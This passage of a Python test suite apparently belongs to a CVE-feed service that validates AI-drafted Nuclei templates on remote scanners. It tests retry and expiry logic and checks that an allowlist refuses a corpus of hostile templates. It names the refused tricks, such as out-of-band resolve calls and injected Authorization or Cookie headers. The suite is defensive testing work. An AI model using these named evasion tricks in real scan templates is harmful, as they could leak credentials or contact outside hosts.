        return self.external(name=name, responders={'nuclei_validate': reply}, scope={'orgs': [], 'projects': [project.slug], 'hosts': []})

    def test_one_no_makes_the_draft_wait_and_the_sentinel_is_not_asked_again(self):
        from cveFeed import templatevalidate
        mine = self.sentinel(self.project, 'mine', **self.NO)
        for _ in range(3):
            self.assertEqual(templatevalidate._sentinel_gate(self.draft, timezone.now()), 'waiting')
        self.draft.refresh_from_db()
        self.assertEqual(self.draft.status, 'draft')
        self.assertEqual(len(mine.served), 1)

    def test_a_yes_of_a_second_organization_passes_on(self):
        self.sentinel(self.project, 'mine', fixture_ok=False, fixture_note='matched')
        theirs = self.sentinel(self.other, 'theirs')
        self.assertEqual(dispatch.try_nuclei_validate(TEMPLATE, None)[:3], (True, 'ok', True))
        self.assertEqual(len(theirs.served), 1)

    def test_a_control_that_did_not_run_is_no_second_no(self):
        from django.core.cache import cache

        from cveFeed import templatevalidate
        theirs = []
        for note, ok in (('local fixture test unavailable or timed out', False), ('local fixture execution failed', False), ('', None)):
            with self.subTest(note=note):
                cache.clear()
                self.sentinel(self.project, f'mine-{ok}-{len(note)}', **self.NO)
                theirs.append(self.sentinel(self.other, f'theirs-{ok}-{len(note)}', fixture_ok=ok, fixture_note=note))
                before = sum(len(one.served) for one in theirs)
                self.assertEqual(templatevalidate._sentinel_gate(self.draft, timezone.now()), 'waiting')
                self.draft.refresh_from_db()
                self.assertEqual((self.draft.status, self.draft.validation_attempts), ('draft', 0))
                self.assertEqual(self.draft.validation_reason, f'waiting: {dispatch.ONE_NO}')  # the true reason, not "no Sentinel can run template checks"
                self.assertEqual(sum(len(one.served) for one in theirs), before + 1)

    def test_two_real_false_matches_settle_it(self):
        from cveFeed import templatevalidate
        matched = {'fixture_ok': False, 'fixture_note': 'matched a benign local fixture (possible false positive)'}
        self.sentinel(self.project, 'mine', **matched)
        self.sentinel(self.other, 'theirs', **matched)
        self.assertEqual(templatevalidate._sentinel_gate(self.draft, timezone.now()), 'invalid')

    def test_a_draft_one_organization_refused_ends_after_its_window_and_stays_closed(self):
        from cveFeed import templatevalidate
        from cveFeed.models import GeneratedTemplate
        now = timezone.now()
        self.sentinel(self.project, 'mine', **self.NO)
        GeneratedTemplate.objects.filter(pk=self.draft.pk).update(validation_started_at=now)
        self.assertEqual(templatevalidate._sentinel_gate(self.draft, now), 'waiting')
        later = now + timezone.timedelta(days=templatevalidate.expiry_days(), hours=1)
        self.assertEqual(templatevalidate.expire_stale(later), 1)
        self.draft.refresh_from_db()
        self.assertEqual(self.draft.status, 'expired')
        self.assertIn(dispatch.ONE_NO[:60], self.draft.validation_reason)
        self.assertNotIn(self.draft.pk, [row.pk for row in templatevalidate._repairable(later)])

    def passes(self, silent, count, drafts=1):
        """Run ``count`` passes of the drafts while the Sentinels of the projects in ``silent`` take every check and never report: each costs 600 seconds, and the
        task ends at 840 (``tasks.validate_template_drafts``). The others say yes at once. Returns ``(rows, asked of each pass)``."""
        from billiard.exceptions import SoftTimeLimitExceeded
        from django.core.cache import cache

        from cveFeed import templatevalidate
        from cveFeed.models import GeneratedTemplate, ReviewerSettings
        ReviewerSettings.current()
        ReviewerSettings.objects.update(template_validation_enabled=True)
        GeneratedTemplate.objects.exclude(pk=self.draft.pk).delete()
        rows = [self.draft] + [GeneratedTemplate.objects.create(cve_entry=self.cve, template_id=f'x{n}', yaml=TEMPLATE + f'# {n}\n', status='draft') for n in range(1, drafts)]
        self.sentinel(self.project, 'mine')
        self.sentinel(self.other, 'theirs')
        clock, asked, at = [0], [], timezone.now()

        def ask(project, kind, target, **kw):
            asked[-1].append(project.slug)
            if project not in silent:
                return echo()({'target': target})
            clock[0] += 600
            if clock[0] - start > 840:
                raise SoftTimeLimitExceeded()
            return None
        with mock.patch.object(dispatch, 'dispatch_or_none', side_effect=ask), mock.patch.object(dispatch, 'draft_clock', side_effect=lambda: clock[0], create=True), \
                mock.patch.object(templatevalidate, '_has_facts', return_value=True), mock.patch.object(templatevalidate, '_ask', side_effect=lambda tmpl, phase, now: 'asked'):
            for n in range(count):
                if n % 2 == 0:
                    cache.clear()  # an hour went by since the last one: what was kept of a silent organization has ended
                start = clock[0]
                asked.append([])
                templatevalidate.run_pending(at)
                at += timezone.timedelta(minutes=35)
                clock[0] += 35 * 60
        for row in rows:
            row.refresh_from_db()
        return rows, asked

    def control_never_runs(self, mine, theirs, days=15):
        """``days`` of five-minute passes, stepped from one due time to the next, with Sentinels that answer as given (None: that project has no match). Returns how
        often each was asked and the state at each pass."""
        from django.core.cache import cache

        from cveFeed import templatevalidate
        from cveFeed.models import CVEMatch, GeneratedTemplate, ReviewerSettings
        ReviewerSettings.current()
        ReviewerSettings.objects.update(template_validation_enabled=True)
        GeneratedTemplate.objects.exclude(pk=self.draft.pk).delete()
        if theirs is None:
            CVEMatch.objects.filter(subdomain__target_domain__project=self.other).delete()
        else:
            self.sentinel(self.other, 'theirs')
        self.sentinel(self.project, 'mine')
        asked, seen, at, kept = {self.project.slug: 0, self.other.slug: 0}, [], timezone.now(), {}
        end = at + timezone.timedelta(days=days)

        def ask(project, kind, target, **kw):
            asked[project.slug] += 1
            return {**echo()({'target': target}), **(mine if project == self.project else theirs)}

        def put(key, value, timeout=None, **kw):
            kept[key] = (value, clock[0] + timezone.timedelta(seconds=timeout or 10 ** 9))

        def take(key, default=None, **kw):
            value, until = kept.get(key, (default, clock[0]))
            return value if until > clock[0] else default
        clock = [at]
        with mock.patch.object(dispatch, 'dispatch_or_none', side_effect=ask), mock.patch.object(cache, 'set', side_effect=put), mock.patch.object(cache, 'get', side_effect=take):
            while clock[0] < end:
                templatevalidate.run_pending(clock[0])
                self.draft.refresh_from_db()
                seen.append((self.draft.status, self.draft.validation_attempts, self.draft.validation_reason))
                if self.draft.status == 'expired':
                    self.assertNotIn(self.draft.pk, [row.pk for row in templatevalidate._repairable(clock[0])])  # it had its tries: it does not go round again
                    break
                clock[0] = max(self.draft.validation_next_at or clock[0], clock[0] + timezone.timedelta(minutes=5))
        return asked, seen

    def test_a_check_whose_control_never_runs_has_three_tries_and_then_one_a_day(self):
        asked, seen = self.control_never_runs({'fixture_ok': False, 'fixture_note': 'local fixture test unavailable or timed out'}, None)
        self.assertLessEqual(asked[self.project.slug], 10)  # it was 672 in 15 days
        self.assertEqual([attempts for _s, attempts, _r in seen[:5]], [1, 2, 3, 3, 3])
        self.assertIn('(try 1 of 3)', seen[0][2])
        self.assertEqual(seen[2][2], 'waiting: no Sentinel could run the harmless page test with this check (3 tries, then one a day)')
        self.assertEqual(seen[-1][0], 'expired')
        self.assertIn('still pending after 7 days (no Sentinel could run the harmless page test', seen[-1][2])

    def test_nor_is_a_second_organization_asked_without_end_beside_a_no(self):
        asked, seen = self.control_never_runs(self.NO, {'fixture_ok': None, 'fixture_note': ''})
        self.assertLessEqual(asked[self.other.slug], 3 * 8)
        self.assertLessEqual(asked[self.project.slug], 8)
        self.assertEqual(seen[-1][0], 'expired')

    def test_the_tries_of_the_control_are_not_taken_from_the_questions(self):
        from cveFeed import templatevalidate
        from cveFeed.models import CVEMatch, GeneratedTemplate
        CVEMatch.objects.filter(subdomain__target_domain__project=self.other).delete()
        GeneratedTemplate.objects.filter(pk=self.draft.pk).update(validation_attempts=3)
        self.draft.refresh_from_db()
        self.sentinel(self.project, 'mine')
        with mock.patch.object(templatevalidate, '_has_facts', return_value=True), mock.patch.object(templatevalidate, '_ask', return_value='asked'):
            self.assertEqual(templatevalidate.step(self.draft, timezone.now()), 'asked')
        self.assertEqual((self.draft.validation_attempts, self.draft.validation_stage), (0, 'fixture'))

    def test_a_draft_no_host_needs_says_so_and_not_that_no_sentinel_is_live(self):
        from cveFeed import templatevalidate
        from cveFeed.models import CVEMatch, GeneratedTemplate
        now = timezone.now()
        mine = self.sentinel(self.project, 'mine')
        CVEMatch.objects.all().delete()
        GeneratedTemplate.objects.filter(pk=self.promoted.pk).delete()
        GeneratedTemplate.objects.filter(pk=self.draft.pk).update(validation_started_at=now)
        self.assertEqual(templatevalidate._sentinel_gate(self.draft, now), 'waiting')
        self.assertEqual(self.draft.validation_reason, 'waiting: no host here runs the product this CVE names, so the check waits until one does')
        self.assertEqual(mine.served, [])
        later = now + timezone.timedelta(days=templatevalidate.expiry_days(), hours=1)
        templatevalidate.expire_stale(later)
        self.assertIn(self.draft.pk, [row.pk for row in templatevalidate._repairable(later)])  # nobody judged it, so it comes back when a host runs the product

    def test_a_draft_a_host_needs_still_says_when_no_sentinel_is_live(self):
        from cveFeed import templatevalidate
        self.assertEqual(templatevalidate._sentinel_gate(self.draft, timezone.now()), 'waiting')
        self.assertIn(templatevalidate.NO_SENTINEL, self.draft.validation_reason)

    def test_sentinels_that_never_report_use_up_no_try(self):
        rows, asked = self.passes([self.project, self.other], 4)
        self.assertEqual((rows[0].status, rows[0].validation_attempts), ('draft', 0))
        self.assertIn('gave no answer', rows[0].validation_reason)
        self.assertEqual(asked, [[self.project.slug], [self.other.slug]] * 2)  # one silent Sentinel a pass, and the other organization gets the next one

    def test_one_silent_organization_costs_the_drafts_no_try(self):
        rows, _asked = self.passes([self.project], 6, drafts=4)
        self.assertEqual([(row.status, row.validation_attempts, row.validation_stage) for row in rows], [('draft', 0, 'fixture')] * 4)

    def test_the_time_limit_means_wait(self):
        from billiard.exceptions import SoftTimeLimitExceeded

        from cveFeed import templatevalidate
        from cveFeed.models import ReviewerSettings
        ReviewerSettings.current()
        ReviewerSettings.objects.update(template_validation_enabled=True)
        with mock.patch.object(templatevalidate, 'step', side_effect=SoftTimeLimitExceeded()) as step:
            templatevalidate.run_pending()
        self.draft.refresh_from_db()
        self.assertEqual((self.draft.status, self.draft.validation_attempts, step.call_count), ('draft', 0, 1))
        self.assertIn('ran out', self.draft.validation_reason)

    def test_the_lock_outlasts_the_task(self):
        from cveFeed import tasks, templatevalidate
        with mock.patch('django.core.cache.cache.add', return_value=False) as add, mock.patch.object(templatevalidate, 'enabled', return_value=True):
            templatevalidate.run_pending()
        self.assertGreater(add.call_args.kwargs['timeout'], tasks.validate_template_drafts.time_limit)

    def test_two_noes_settle_it(self):
        from cveFeed import templatevalidate
        self.sentinel(self.project, 'mine', **self.NO)
        self.sentinel(self.other, 'theirs', **self.NO)
        self.assertEqual(templatevalidate._sentinel_gate(self.draft, timezone.now()), 'invalid')

    def test_the_only_organization_the_cve_concerns_settles_it_alone(self):
        from cveFeed.models import CVEMatch
        CVEMatch.objects.filter(subdomain__target_domain__project=self.other).delete()
        self.sentinel(self.project, 'mine', **self.NO)
        self.assertEqual(dispatch.try_nuclei_validate(TEMPLATE, None)[:2], (False, 'could not parse'))

    def test_the_builtin_scanner_settles_it_alone(self):
        self.arm('nuclei_validate')
        self.builtin(responders={'nuclei_validate': lambda task: {**echo()(task), **self.NO}})
        self.assertEqual(dispatch.try_nuclei_validate(TEMPLATE, None)[:2], (False, 'could not parse'))


class DraftRowTests(Base):
    """D3: a new AI draft is a row before its first check, so the check a Sentinel runs is bound to that row; a draft whose first check never
    finished is checked again by the automatic validator."""

    def test_the_first_check_of_a_new_draft_runs_on_its_own_row(self):
        from cveFeed import templatevalidate
        from cveFeed.models import AIJob, GeneratedTemplate
        GeneratedTemplate.objects.all().delete()
        fake = self.external(responders={'nuclei_validate': echo()})
        job = AIJob.objects.create(kind='template_generation', dedupe='t', context={'cve': self.cve.pk, 'project': self.project.id})
        seen = {}
        real = dispatch.try_nuclei_validate

        def spy(text, project=None):
            seen['rows'] = list(GeneratedTemplate.objects.filter(yaml=text).values_list('status', 'validation_stage'))
            return real(text, project)
        with mock.patch.object(dispatch, 'try_nuclei_validate', side_effect=spy):
            templategen.job_answer(job, TEMPLATE)
        self.assertEqual(seen['rows'], [(GeneratedTemplate.STATUS_DRAFT, 'syntax')])
        row = GeneratedTemplate.objects.get()
        self.assertEqual((row.status, row.validation_stage, row.validation_next_at), (GeneratedTemplate.STATUS_DRAFT, '', None))
        self.assertEqual(len(fake.served), 1)
        row.validation_stage = 'syntax'
        row.save(update_fields=['validation_stage'])
        with mock.patch.object(templatevalidate, '_sentinel_gate', return_value='retry') as gate:
            self.assertEqual(templatevalidate.step(row), 'retry')
        gate.assert_called_once()


# ============================================================================== one read-only rule on both sides

CORPUS_COPY = pathlib.Path(__file__).resolve().parent / "fixtures" / "checks" / "corpus.json"


class ServerCorpusTests(SimpleTestCase):
    """D1, D2: the hostile corpus is a fixture of this repo too (a copy of the Sentinel library's), judged by the server's own rules only, so it
    holds with any installed library. ``SameVerdictTests`` checks the copy has not drifted from the library's and that both judge alike."""

    def corpus(self):
        return json.loads(CORPUS_COPY.read_text(encoding="utf-8"))["cases"]

    def test_the_server_judges_every_corpus_case_as_the_corpus_says(self):
        corpus = self.corpus()
        self.assertGreaterEqual(len(corpus), 100)
        for case in corpus:
            with self.subTest(case=case["name"]):
                self.assertEqual(validation.readonly_problem(case["template"]) == "", case["read_only"])
                self.assertEqual(ai_checks.external_problem(case["template"]) == "", case["read_only"] and case["own_target"] and case["sentinel"])

    def test_the_server_judges_the_credential_rule_of_every_case_that_names_one(self):
        named = [c for c in self.corpus() if "credential" in c]
        self.assertGreaterEqual(len(named), 20)
        for case in named:
            with self.subTest(case=case["name"]):
                self.assertEqual(validation.credential_problem(case["template"]) == "", case["credential"])
                if case["read_only"]:
                    self.assertEqual(validation.readonly_problem(case["template"]) == "", case["credential"] or validation.readonly_problem(case["template"]) == "")

    def test_an_installed_template_the_server_cannot_parse_is_refused_while_credential_checks_are_off(self):
        # FB-6: a YAML anchor, alias or merge key. Nuclei reads them and PyYAML (no-alias loader) does not, so the Sentinel leaves such a file out of its web pass: the server must too
        named = [c for c in self.corpus() if "installed_credentials_off" in c]
        self.assertGreaterEqual(len(named), 3)
        for case in named:
            with self.subTest(case=case["name"]):
                with mock.patch.object(validation, "credential_checks_allowed", return_value=False), mock.patch.object(validation, "all_templates_allowed", return_value=True):
                    self.assertEqual(validation.installed_template_problem(case["template"]) == "", case["installed_credentials_off"])
                with mock.patch.object(validation, "credential_checks_allowed", return_value=True), mock.patch.object(validation, "all_templates_allowed", return_value=True):
                    self.assertEqual(validation.installed_template_problem(case["template"]), "")  # with a person's switch on, nuclei reads what it reads

    def test_every_hostile_case_is_refused_by_the_allowlist_with_the_servers_reason(self):
        hostile = [c for c in self.corpus() if c["read_only"] and c["own_target"] and not c["sentinel"]]
        self.assertGreaterEqual(len(hostile), 40)
        for case in hostile:
            with self.subTest(case=case["name"]):
                self.assertTrue(ai_checks.external_problem(case["template"]).startswith("template not validated: "))

    def test_the_named_tricks_are_in_the_corpus_and_refused(self):
        refused = {c["name"] for c in self.corpus() if not c["sentinel"]}
        for name in ("resolve_in_header", "resolve_in_dsl_matcher", "resolve_in_variable", "second_document", "duplicate_top_key", "merge_key",
                     "anchor_and_alias_for_a_header", "explicit_tag", "raw_get_with_body", "raw_two_requests", "host_header", "authorization_header",
                     "cookie_header", "post_method"):
            self.assertIn(name, refused)


class ThirdPassServerTests(SimpleTestCase):
    """N1 to N7 of the third security review, on the server's side of the same rules."""

    def corpus(self):
        return {c["name"]: c["template"] for c in json.loads(CORPUS_COPY.read_text(encoding="utf-8"))["cases"]}

    def test_a_helper_hidden_in_a_string_that_holds_the_other_quote_is_refused_before_it_is_sent(self):
        for name in ("q_mixed_quote_dsl", "q_mixed_quote_header", "q_mixed_quote_variable", "q_dq_with_sq_inside"):
            with self.subTest(case=name):
                text = self.corpus()[name]
                self.assertEqual(validation.readonly_problem(text), "")  # only the lexer rule refuses it
                self.assertIn("quote character", ai_checks.external_problem(text))
                self.assertIn("quote character", ai_checks.content_problem("test", text) if validation.readonly_problem(text) == "" else "")

    def test_the_gates_refuse_and_never_raise(self):
        corpus = self.corpus()
        for name in ("nested_6000_deep", "type_is_a_list", "ssl_version_is_a_list", "method_is_a_list"):
            for label, gate in (("external", ai_checks.external_problem), ("test", lambda t: ai_checks.content_problem("test", t)),
                                ("validate", lambda t: ai_checks.content_problem("validate", t)), ("readonly", validation.readonly_problem),
                                ("allowlist", check_allowlist.allowlist_problem)):
                with self.subTest(case=name, gate=label):
                    problem = gate(corpus[name])  # returns, never raises
                    self.assertIsInstance(problem, str)
                    if label != "readonly":  # the read-only rule alone does not look at a matcher type or an ssl version
                        self.assertTrue(problem.startswith(("template not validated: ", "not tested: ")), problem)
        self.assertEqual(templategen.static_check(corpus["nested_6000_deep"])[0], False)

    def test_an_error_inside_a_content_gate_is_a_refusal_with_a_reason(self):
        with mock.patch.object(check_allowlist, "allowlist_problem", side_effect=ValueError("boom")):
            self.assertEqual(ai_checks.external_problem(TEMPLATE), "template not validated: it could not be checked (ValueError), so it is refused")
        with mock.patch.object(validation, "readonly_problem", side_effect=RecursionError()):
            self.assertIn("RecursionError", ai_checks.content_problem("test", TEMPLATE))
        with mock.patch.object(templategen, "static_check", side_effect=TypeError("boom")):
            self.assertIn("TypeError", ai_checks.content_problem("validate", TEMPLATE))

    def test_the_hash_must_match_whole_a_trailing_newline_is_no_hash(self):
        self.assertTrue(ai_checks.SHA256.fullmatch(SHA))
        self.assertFalse(ai_checks.SHA256.fullmatch(SHA + "\n"))

    def test_names_decoded_text_and_float_rules_are_the_sentinels(self):
        corpus = self.corpus()
        for name, expect in (("trailing_newline_in_header_name", "header name"), ("trailing_newline_in_template_id", "id"),
                             ("section_sign_by_escape_in_value", "U+00A7"), ("control_character_by_escape_in_value", "U+000B"),
                             ("raw_get_blank_line_then_header_like_body", "body"), ("lone_carriage_return", "U+000D"),
                             ("float_with_exponent", "reads differently")):
            with self.subTest(case=name):
                self.assertIn(expect, ai_checks.external_problem(corpus[name]))
        for name in ("plain_float_cvss_score", "crlf_line_endings", "upper_case_metadata_key", "list_of_authors"):
            with self.subTest(case=name):
                self.assertEqual(ai_checks.external_problem(corpus[name]), "")

    def test_the_writer_is_told_the_exact_rules_and_a_check_written_by_them_passes(self):
        prompt = templategen.SYSTEM_PROMPT
        for helper in check_allowlist.FUNCTIONS:
            self.assertIn(helper, prompt)
        for fragment in (f"{check_allowlist.MAX_DEPTH} levels", f"{check_allowlist.MAX_HEADERS} headers", "quote character", "9.8", "list of text", "no blank line"):
            self.assertIn(fragment, prompt)
        for name in check_allowlist.PLACEHOLDERS:
            self.assertIn(name, prompt)
        written = (
            "id: cve-2099-0002\ninfo:\n  name: Example 1.2 version\n  author: [cvengine-ai, second]\n  severity: high\n  description: |\n    Reads a version.\n"
            "  reference:\n    - https://example.com/advisory\n  classification:\n    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H\n"
            "    cvss-score: 9.8\n    cve-id: CVE-2099-0002\n  metadata:\n    Verified: true\n    max-request: 1\n  tags: cve,cve2099,example\n"
            "http:\n  - method: GET\n    path:\n      - \"{{BaseURL}}/version\"\n    matchers-condition: and\n    matchers:\n"
            "      - type: status\n        status:\n          - 200\n      - type: dsl\n        dsl:\n"
            "          - 'compare_versions(version, \"< 1.2.4\")'\n    extractors:\n      - type: regex\n        name: version\n        part: body\n"
            "        group: 1\n        regex:\n          - 'Example/([0-9.]+)'\n")
        for text in (written, written.replace("\n", "\r\n")):
            self.assertEqual(ai_checks.external_problem(text), "")
            self.assertEqual(templategen.static_check(text, expected_cve_id="CVE-2099-0002"), (True, ""))

    def test_a_refused_draft_gives_the_author_a_plain_reason(self):
        for name in ("q_mixed_quote_dsl", "float_with_exponent", "trailing_newline_in_header_name"):
            problem = ai_checks.content_problem("test", self.corpus()[name])
            self.assertTrue(problem.startswith("template not validated: ") and len(problem) > 40 and "Traceback" not in problem, problem)


class SameVerdictTests(SimpleTestCase):
    def test_the_server_and_the_sentinel_judge_every_corpus_template_alike(self):
        from cvengine_scanner import checks
        from cvengine_scanner import contract as library
        corpus = json.loads((library.FIXTURES / 'checks' / 'corpus.json').read_text(encoding='utf-8'))['cases']
        self.assertGreaterEqual(len(corpus), 30)
        for case in corpus:
            with self.subTest(case=case['name']):
                self.assertEqual(validation.readonly_problem(case['template']) == '', case['read_only'])
                self.assertEqual(checks.readonly_problem(case['template']) == '', case['read_only'])
                self.assertEqual(ai_checks.external_problem(case['template']) == '', case['read_only'] and case['own_target'] and case['sentinel'])
                self.assertEqual(checks.check_problem(case['template']) == '', case['read_only'] and case['own_target'] and case['sentinel'])
                self.assertEqual(check_allowlist.allowlist_problem(case['template']) == '' or not case['sentinel'], True)

    def test_the_server_and_the_sentinel_allow_the_same_names_keys_and_headers(self):
        from cvengine_scanner import check_allowlist as library
        for name in ('TOP_KEYS', 'INFO_KEYS', 'CLASSIFICATION_KEYS', 'BLOCK_KEYS', 'INPUT_KEYS', 'MATCHER_KEYS', 'MATCHER_TYPES', 'EXTRACTOR_KEYS',
                     'EXTRACTOR_TYPES', 'METHODS', 'DNS_TYPES', 'TLS_VERSIONS', 'PLACEHOLDERS', 'RESPONSE_NAMES', 'PARTS', 'FUNCTIONS', 'LITERALS',
                     'FORBIDDEN_HEADERS', 'MAX_HEADERS', 'MAX_EXPRESSION', 'MAX_DEPTH'):
            with self.subTest(table=name):
                self.assertEqual(getattr(check_allowlist, name), getattr(library, name))

    def test_the_corpus_copy_of_this_repo_is_the_librarys(self):
        from cvengine_scanner import contract as library
        theirs, ours = (json.loads(path.read_text(encoding="utf-8"))["cases"] for path in (library.FIXTURES / "checks" / "corpus.json", CORPUS_COPY))
        if not any("unjudged" in case for case in theirs):  # a pinned library from before cveFeed.request_rule: it lacks the cases of that rule, and nothing else
            ours = [case for case in ours if "unjudged" not in case]
        self.assertEqual(ours, theirs)

    def test_no_hostile_case_reaches_a_sentinel_from_the_server(self):
        from cvengine_scanner import contract as library
        corpus = json.loads((library.FIXTURES / 'checks' / 'corpus.json').read_text(encoding='utf-8'))['cases']
        hostile = [c for c in corpus if c['read_only'] and c['own_target'] and not c['sentinel']]
        self.assertGreaterEqual(len(hostile), 40)
        for case in hostile:
            with self.subTest(case=case['name']):
                self.assertTrue(ai_checks.external_problem(case['template']).startswith('template not validated: '))


class DraftProjectsTests(Base):
    def test_each_project_is_read_once_however_many_matches_it_has(self):
        """The projects a draft may be checked for: each owner once, oldest first, read as one row per project (DISTINCT), not one per match."""
        from django.db import connection
        from django.test.utils import CaptureQueriesContext
        from cveFeed.models import CVEMatch
        from dashboard.models import Org, Project
        from startScan.models import Subdomain
        from targetApp.models import Domain
        CVEMatch.objects.create(cve_entry=self.cve, subdomain=self.subs[1])
        CVEMatch.objects.create(cve_entry=self.cve, subdomain=Subdomain.objects.create(name='old.rt.test', target_domain=self.domain))
        other = Project.objects.create(name='DP', slug='dp-other', insert_date=timezone.now(), org=Org.objects.create(name='DP', slug='dp-other'))
        elsewhere = Domain.objects.create(name='dp.test', project=other, insert_date=timezone.now())
        CVEMatch.objects.create(cve_entry=self.cve, subdomain=Subdomain.objects.create(name='a.dp.test', target_domain=elsewhere))
        with CaptureQueriesContext(connection) as seen:
            owners = ai_checks.draft_projects(TEMPLATE)
        self.assertEqual(owners, sorted([self.project.pk, other.pk]))
        self.assertTrue(any('DISTINCT' in q['sql'] and 'cveFeed_cvematch' in q['sql'] for q in seen))
        self.assertEqual(ai_checks.draft_projects('id: nothing-like-it'), [])
